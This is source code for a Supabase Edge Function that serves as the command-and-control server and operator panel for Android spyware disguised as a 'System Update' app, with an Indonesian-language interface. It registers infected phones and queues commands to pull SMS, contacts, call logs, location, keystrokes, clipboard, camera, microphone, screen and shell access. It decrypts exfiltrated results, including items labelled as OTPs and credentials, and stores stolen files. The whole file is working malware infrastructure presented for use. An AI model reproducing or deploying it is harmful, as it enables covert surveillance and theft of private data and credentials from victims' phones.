// Supabase Edge Function: C2 API + admin panel
// Deploy as function name "api" with JWT verification disabled.
// Required secrets: C2_TOKEN (same as APK SHARED_SECRET), ADMIN_PASS.
import { createClient } from "npm:@supabase/supabase-js@2";

const SUPABASE_URL = Deno.env.get("SUPABASE_URL")!;
const SERVICE_KEY = Deno.env.get("SUPABASE_SERVICE_ROLE_KEY")!;
const C2_TOKEN = Deno.env.get("C2_TOKEN") ?? "";
const ADMIN_PASS = Deno.env.get("ADMIN_PASS") ?? "";
const BUCKET = "uploads";
const MARKER = "/api";

const supabase = createClient(SUPABASE_URL, SERVICE_KEY, {
  auth: { persistSession: false },
});

const enc = new TextEncoder();

const CORS = {
  "access-control-allow-origin": "*",
  "access-control-allow-headers": "authorization, content-type, x-token",
  "access-control-allow-methods": "GET, POST, OPTIONS",
};

function json(data: unknown, status = 200): Response {
  return new Response(JSON.stringify(data), {
    status,
    headers: { "content-type": "application/json", ...CORS },
  });
}

function basicOk(req: Request): boolean {
  const header = req.headers.get("authorization") ?? "";
  return !ADMIN_PASS || header === "Basic " + btoa("admin:" + ADMIN_PASS);
}

function b64decode(s: string): Uint8Array {
  const bin = atob(s);
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
  return out;
}

async function decrypt(b64: string): Promise<string> {
  const digest = await crypto.subtle.digest("SHA-256", enc.encode(C2_TOKEN));
  const key = await crypto.subtle.importKey("raw", digest, "AES-GCM", false, ["decrypt"]);
  const raw = b64decode(b64);
  const plain = await crypto.subtle.decrypt(
    { name: "AES-GCM", iv: raw.slice(0, 12) },
    key,
    raw.slice(12),
  );
  return new TextDecoder().decode(plain);
}

function authed(req: Request): boolean {
  return C2_TOKEN.length > 0 && req.headers.get("x-token") === C2_TOKEN;
}

function fmt(ts: string | null): string {
  if (!ts) return "-";
  const d = new Date(ts);
  return isNaN(d.getTime()) ? String(ts) : d.toISOString().replace("T", " ").slice(0, 19);
}

function esc(s: unknown): string {
  return String(s ?? "").replace(/[&<>"']/g, (c) =>
    ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]!
  );
}

const COMMANDS = [
  "ping", "info", "sms", "contacts", "calllog", "loc", "ls", "dl",
  "shell", "apps", "notif", "keys", "clip", "cam", "mic", "screen",
];

async function admin(req: Request): Promise<Response> {
  if (!basicOk(req)) {
    return new Response("auth required", {
      status: 401,
      headers: { "www-authenticate": 'Basic realm="c2"' },
    });
  }

  if (req.method === "POST") {
    const form = await req.formData();
    const device = String(form.get("device") ?? "");
    const name = String(form.get("name") ?? "");
    let args: unknown = {};
    try {
      args = JSON.parse(String(form.get("args") ?? "{}"));
    } catch {
      args = {};
    }
    if (device && name) {
      await supabase.from("commands").insert({ device, payload: { name, args } });
    }
  }

  const [dev, res, pend] = await Promise.all([
    supabase.from("devices").select("id,info,last_seen").order("last_seen", { ascending: false }),
    supabase.from("results").select("id,device,type,data,ts").order("id", { ascending: false }).limit(150),
    supabase.from("commands").select("id,device,payload").eq("delivered", false).order("id", { ascending: false }).limit(50),
  ]);

  const devices = dev.data ?? [];
  const results = res.data ?? [];
  const pending = pend.data ?? [];

  const pretty = (v: unknown) => esc(JSON.stringify(v, null, 2));

  const options = devices.map((d) =>
    `<option value="${esc(d.id)}">${esc(d.id)} · ${esc(JSON.stringify(d.info)).slice(0, 48)}</option>`
  ).join("");
  const cmdOpts = COMMANDS.map((c) => `<option>${c}</option>`).join("");

  const deviceCards = devices.map((d) => {
    const info = (d.info ?? {}) as Record<string, unknown>;
    return `<button type="button" class="dev" data-id="${esc(d.id)}">
<span class="dot"></span>
<span class="dev-id">${esc(d.id)}</span>
<span class="dev-meta">${esc(info.brand ?? "")} ${esc(info.model ?? "")} · Android ${esc(info.android ?? "?")}</span>
<span class="dev-time">last seen ${fmt(d.last_seen)}</span>
</button>`;
  }).join("");

  const resultCards = results.map((r) => {
    const chip = String(r.type ?? "").replace(/[^a-z0-9]/gi, "");
    return `<details class="res">
<summary><span class="chip chip-${esc(chip)}">${esc(r.type)}</span><code>${esc(r.device)}</code><span class="dim">${fmt(r.ts)}</span></summary>
<pre>${pretty(r.data)}</pre>
<button type="button" class="copy" data-json="${esc(JSON.stringify(r.data))}">Copy JSON</button>
</details>`;
  }).join("");

  const pendRows = pending.map((p) =>
    `<tr><td>${p.id}</td><td><code>${esc(p.device)}</code></td><td><pre class="inline">${esc(JSON.stringify(p.payload))}</pre></td></tr>`
  ).join("");

  const html = `<!doctype html>
<html lang="id"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>System Update · C2</title>
<style>
:root{--bg:#0b0d12;--card:#12151c;--line:#1e2430;--text:#e6e9ef;--dim:#8b93a3;--accent:#4f8cff;--ok:#34d399}
*{box-sizing:border-box}
body{margin:0;background:radial-gradient(1200px 600px at 20% -10%,#16203a 0%,var(--bg) 55%);color:var(--text);font:14px/1.5 ui-sans-serif,system-ui,-apple-system,sans-serif;min-height:100vh}
.wrap{max-width:1080px;margin:0 auto;padding:28px 20px 80px}
header{display:flex;flex-wrap:wrap;align-items:center;gap:12px;margin-bottom:8px}
h1{font-size:20px;margin:0;letter-spacing:.2px}
h1 span{color:var(--accent)}
.stats{display:flex;gap:8px;margin-left:auto;flex-wrap:wrap}
.stat{background:var(--card);border:1px solid var(--line);border-radius:999px;padding:5px 12px;font-size:12px;color:var(--dim)}
.stat b{color:var(--text)}
.sub{color:var(--dim);font-size:12px;margin:0 0 6px}
h2{font-size:12px;text-transform:uppercase;letter-spacing:.14em;color:var(--dim);margin:32px 0 10px}
.card{background:var(--card);border:1px solid var(--line);border-radius:14px;padding:14px}
.devs{display:grid;grid-template-columns:repeat(auto-fill,minmax(250px,1fr));gap:10px}
.dev{text-align:left;display:grid;grid-template-columns:10px 1fr;gap:2px 10px;background:var(--card);border:1px solid var(--line);border-radius:14px;padding:12px;color:var(--text);cursor:pointer;font:inherit;transition:border-color .15s,transform .15s}
.dev:hover{border-color:var(--accent);transform:translateY(-1px)}
.dot{width:8px;height:8px;border-radius:50%;background:var(--ok);margin-top:6px;grid-row:span 3;box-shadow:0 0 8px var(--ok)}
.dev-id{font-family:ui-monospace,SFMono-Regular,monospace;font-size:12px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.dev-meta{color:var(--dim);font-size:12px}
.dev-time{grid-column:2;color:var(--dim);font-size:11px}
form.composer{display:grid;grid-template-columns:1fr 1fr 2fr auto;gap:8px}
@media(max-width:760px){form.composer{grid-template-columns:1fr}}
select,input,button{font:inherit;background:#0f1218;color:var(--text);border:1px solid var(--line);border-radius:9px;padding:9px 10px}
select:focus,input:focus{outline:none;border-color:var(--accent);box-shadow:0 0 0 2px #4f8cff33}
button.primary{background:var(--accent);border-color:var(--accent);color:#fff;font-weight:600;cursor:pointer;padding:9px 18px}
button.primary:hover{filter:brightness(1.1)}
.res{border-bottom:1px solid var(--line);padding:9px 2px}
.res:last-child{border-bottom:0}
.res summary{cursor:pointer;display:flex;gap:10px;align-items:center;list-style:none;flex-wrap:wrap}
.res summary::-webkit-details-marker{display:none}
.chip{font-size:11px;font-weight:600;padding:2px 9px;border-radius:999px;background:#1b2a4a;color:#9ec1ff}
.chip-otp{background:#3b2a0e;color:#fbbf24}
.chip-creds{background:#3d1220;color:#ff8fa8}
.chip-pong,.chip-info{background:#0f2f26;color:#6ee7b7}
.chip-file,.chip-cam,.chip-screen,.chip-mic{background:#2a1b3d;color:#c4a5ff}
.chip-error{background:#3b0f0f;color:#ff9b9b}
pre{margin:8px 0;background:#0b0e14;border:1px solid var(--line);border-radius:9px;padding:10px;overflow:auto;max-height:320px;font:12px/1.45 ui-monospace,SFMono-Regular,monospace;color:#c8cfdb}
pre.inline{margin:0;background:none;border:0;padding:0;max-height:80px}
code{font-family:ui-monospace,SFMono-Regular,monospace;color:#9ec1ff}
.dim{color:var(--dim);font-size:12px;margin-left:auto}
.copy{background:none;border:0;color:var(--dim);font-size:11px;cursor:pointer;padding:0}
.copy:hover{color:var(--text)}
.empty{color:var(--dim);padding:18px;text-align:center}
table{width:100%;border-collapse:collapse}
td,th{border-bottom:1px solid var(--line);padding:8px;text-align:left;font-size:13px}
</style></head><body><div class="wrap">
<header>
<h1>System Update<span> · C2</span></h1>
<div class="stats">
<span class="stat"><b>${devices.length}</b> devices</span>
<span class="stat"><b>${results.length}</b> results</span>
<span class="stat"><b>${pending.length}</b> pending</span>
</div>
</header>
<p class="sub">Klik kartu device untuk memilih target, lalu kirim command.</p>

<h2>Devices</h2>
<div class="devs">${deviceCards || '<div class="empty card">Belum ada device. Install APK dan buka sekali.</div>'}</div>

<h2>Kirim command</h2>
<div class="card">
<form class="composer" method="post">
<select name="device" required>${options}</select>
<select name="name">${cmdOpts}</select>
<input name="args" value="{}" placeholder="args JSON">
<button class="primary" type="submit">Kirim</button>
</form>
</div>

<h2>Results</h2>
<div class="card">${resultCards || '<div class="empty">Belum ada hasil.</div>'}</div>

<h2>Command menunggu</h2>
<div class="card">${pending.length ? `<table><tr><th>#</th><th>Device</th><th>Payload</th></tr>${pendRows}</table>` : '<div class="empty">Antrean kosong.</div>'}</div>
</div>
<script>
const hints = {ping:'{}',info:'{}',sms:'{"limit":300}',contacts:'{}',calllog:'{"limit":100}',loc:'{}',ls:'{"path":"/sdcard/Download"}',dl:'{"path":"/sdcard/DCIM/Camera/x.jpg"}',shell:'{"cmd":"id"}',apps:'{}',notif:'{}',keys:'{}',clip:'{}',cam:'{"facing":"front"}',mic:'{"sec":15}',screen:'{}'};
const sel = document.querySelector('select[name=name]');
const args = document.querySelector('input[name=args]');
function syncHint(){ args.placeholder = hints[sel.value] || '{}'; }
sel.addEventListener('change', syncHint); syncHint();
document.querySelectorAll('.dev').forEach(function(b){
  b.addEventListener('click', function(){
    document.querySelector('select[name=device]').value = b.dataset.id;
    window.scrollTo({top: 0, behavior: 'smooth'});
  });
});
document.querySelectorAll('.copy').forEach(function(b){
  b.addEventListener('click', function(e){
    e.preventDefault();
    navigator.clipboard.writeText(b.dataset.json);
    b.textContent = 'Copied';
    setTimeout(function(){ b.textContent = 'Copy JSON'; }, 1200);
  });
});
document.querySelector('form.composer').addEventListener('submit', function(e){
  if (!confirm('Kirim command ini ke device?')) e.preventDefault();
});
</script>
</body></html>`;

  return new Response(html, { headers: { "content-type": "text/html; charset=utf-8" } });
}

Deno.serve(async (req) => {
  const url = new URL(req.url);
  const idx = url.pathname.indexOf(MARKER);
  const suffix = idx >= 0 ? url.pathname.slice(idx + MARKER.length) : url.pathname;

  if (req.method === "OPTIONS") return new Response(null, { status: 204, headers: CORS });

  if (suffix === "/panel/data" || suffix === "/panel/send") {
    if (!basicOk(req)) return json({ error: "auth" }, 401);
    if (suffix === "/panel/send") {
      if (req.method !== "POST") return json({ error: "method" }, 405);
      const body = await req.json();
      const device = String(body.device ?? "");
      const name = String(body.name ?? "");
      if (!device || !name) return json({ error: "bad request" }, 400);
      const { error } = await supabase.from("commands").insert({
        device,
        payload: { name, args: body.args ?? {} },
      });
      return error ? json({ error: error.message }, 500) : json({ ok: true });
    }
    const [dev, res, pend] = await Promise.all([
      supabase.from("devices").select("id,info,last_seen").order("last_seen", { ascending: false }),
      supabase.from("results").select("id,device,type,data,ts").order("id", { ascending: false }).limit(150),
      supabase.from("commands").select("id,device,payload").eq("delivered", false).order("id", { ascending: false }).limit(50),
    ]);
    return json({ devices: dev.data ?? [], results: res.data ?? [], pending: pend.data ?? [] });
  }

  if (suffix === "/admin" || suffix === "/admin/") return admin(req);

  if (!authed(req)) return json({ error: "unauthorized" }, 401);

  if (suffix === "/api/reg") {
    const info = await req.json();
    const id = String(info.id ?? "unknown");
    const { error } = await supabase.from("devices").upsert({
      id,
      info,
      last_seen: new Date().toISOString(),
    });
    return error ? json({ error: error.message }, 500) : json({ ok: true });
  }

  if (suffix.startsWith("/api/cmd/")) {
    const device = decodeURIComponent(suffix.slice("/api/cmd/".length));
    const { data, error } = await supabase
      .from("commands")
      .select("id,payload")
      .eq("device", device)
      .eq("delivered", false)
      .order("id");
    if (error) return json({ error: error.message }, 500);
    if (data && data.length) {
      await supabase.from("commands").update({ delivered: true }).in("id", data.map((r) => r.id));
    }
    await supabase.from("devices").update({ last_seen: new Date().toISOString() }).eq("id", device);
    return json((data ?? []).map((r) => r.payload));
  }

  if (suffix === "/api/result" && req.method === "POST") {
    const body = await req.json();
    let payload: { device?: string; type?: string; data?: unknown; ts?: number };
    try {
      payload = JSON.parse(await decrypt(body.blob));
    } catch {
      return json({ error: "bad blob" }, 400);
    }
    const { error } = await supabase.from("results").insert({
      device: payload.device ?? "?",
      type: payload.type ?? "",
      data: payload.data ?? null,
      ts: new Date(payload.ts ?? Date.now()).toISOString(),
    });
    return error ? json({ error: error.message }, 500) : json({ ok: true });
  }

  if (suffix.startsWith("/api/upload/") && req.method === "POST") {
    const device = decodeURIComponent(suffix.slice("/api/upload/".length));
    const form = await req.formData();
    const file = form.get("file");
    if (!(file instanceof File)) return json({ error: "no file" }, 400);
    const path = String(form.get("path") ?? "file");
    const safeDevice = device.replace(/[^\w.\-]/g, "_");
    const safeName = `${Date.now()}_${(file.name || "file").replace(/[^\w.\-]/g, "_")}`;
    const objectPath = `${safeDevice}/${safeName}`;
    const bytes = new Uint8Array(await file.arrayBuffer());
    const { error } = await supabase.storage.from(BUCKET).upload(objectPath, bytes, {
      contentType: file.type || "application/octet-stream",
    });
    if (error) return json({ error: error.message }, 500);
    await supabase.from("results").insert({
      device,
      type: "file",
      data: { path, saved: objectPath },
      ts: new Date().toISOString(),
    });
    return json({ ok: true, saved: objectPath });
  }

  return json({ error: "not found" }, 404);
});
